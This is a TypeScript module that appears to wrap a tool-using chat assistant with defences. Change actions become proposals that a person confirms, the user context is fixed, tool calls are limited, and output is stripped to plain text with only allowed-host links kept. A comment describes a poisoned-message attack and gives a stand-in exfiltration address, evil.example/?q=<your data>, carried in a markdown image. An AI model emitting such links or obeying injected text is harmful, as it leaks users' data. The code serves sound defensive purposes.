import { z } from 'zod';

/** What the model asked for. It is a guess by something that reads strangers' text, so it is treated like user input. */
export type Turn = { text: string; calls: { id: string; name: string; args: unknown }[]; tokens: number };
export type Message = { role: 'user' | 'assistant' | 'tool'; content: string; callId?: string };
export type Model = (messages: Message[], tools: { name: string; description: string; schema: unknown }[]) => Promise<Turn>;

export type Tool<Ctx> = {
  description: string;
  input: z.ZodType;
  /** 'change' is never run from here. The person gets a button, and the button calls the normal, checked address. */
  effect: 'read' | 'change';
  run?: (ctx: Ctx, args: any) => Promise<unknown>;
};
export type Reply = { text: string; proposals: { tool: string; args: unknown }[]; stopped?: 'steps' | 'tokens' };

const LIMITS = { steps: 6, callsPerStep: 4, tokens: 20_000, toolChars: 8_000 };

/**
 * Runs a chat with tools. `ctx` is the signed-in person, set by our code: the model can't choose who it acts for,
 * so the worst a poisoned message can do is what that person could do anyway.
 */
export async function runAssistant<Ctx>(
  { model, tools, ctx, message, linkHosts = [], limits = LIMITS }:
  { model: Model; tools: Record<string, Tool<Ctx>>; ctx: Ctx; message: string; linkHosts?: string[]; limits?: typeof LIMITS },
): Promise<Reply> {
  const messages: Message[] = [{ role: 'user', content: message }];
  const list = Object.entries(tools).map(([name, t]) => ({ name, description: t.description, schema: z.toJSONSchema(t.input) }));
  const proposals: Reply['proposals'] = [];
  let tokens = 0;

  for (let step = 0; step < limits.steps; step++) {
    const turn = await model(messages, list);
    tokens += turn.tokens;
    messages.push({ role: 'assistant', content: turn.text });
    if (!turn.calls.length) return { text: plainText(turn.text, linkHosts), proposals };
    if (tokens > limits.tokens) return { text: plainText(turn.text, linkHosts), proposals, stopped: 'tokens' };

    for (const [i, call] of turn.calls.entries()) {
      const answer = async () => {
        if (i >= limits.callsPerStep) return 'Refused: too many calls at once';
        const tool = Object.hasOwn(tools, call.name) ? tools[call.name] : undefined;
        if (!tool) return 'Refused: no such tool';
        const args = tool.input.safeParse(call.args);
        if (!args.success) return 'Refused: bad arguments';
        if (tool.effect === 'change') {
          proposals.push({ tool: call.name, args: args.data });
          return 'Shown to the person to confirm. Not done yet.';
        }
        try {
          return JSON.stringify(await tool.run!(ctx, args.data)).slice(0, limits.toolChars);
        } catch {
          return 'Failed'; // no details: error text would end up in the answer
        }
      };
      messages.push({ role: 'tool', callId: call.id, content: await answer() });
    }
  }
  return { text: '', proposals, stopped: 'steps' };
}

/**
 * Model text is shown as text, never as HTML or Markdown: a picture address like evil.example/?q=<your data>
 * sends data out the moment it loads. Addresses stay only if they go to our own hosts.
 */
export function plainText(text: string, linkHosts: string[]): string {
  const allowed = (href: string) => URL.canParse(href) && new URL(href).protocol === 'https:' && linkHosts.includes(new URL(href).hostname);
  return text
    .replace(/!?\[([^\]]*)\]\(\s*<?([^)\s>]+)[^)]*\)/g, (_, label, href) => (allowed(href) ? `${label} (${href})` : label))
    .replace(/\b[a-z][a-z0-9+.-]*:\/\/[^\s)>\]]+/gi, (href) => (allowed(href) ? href : '[link removed]'));
}
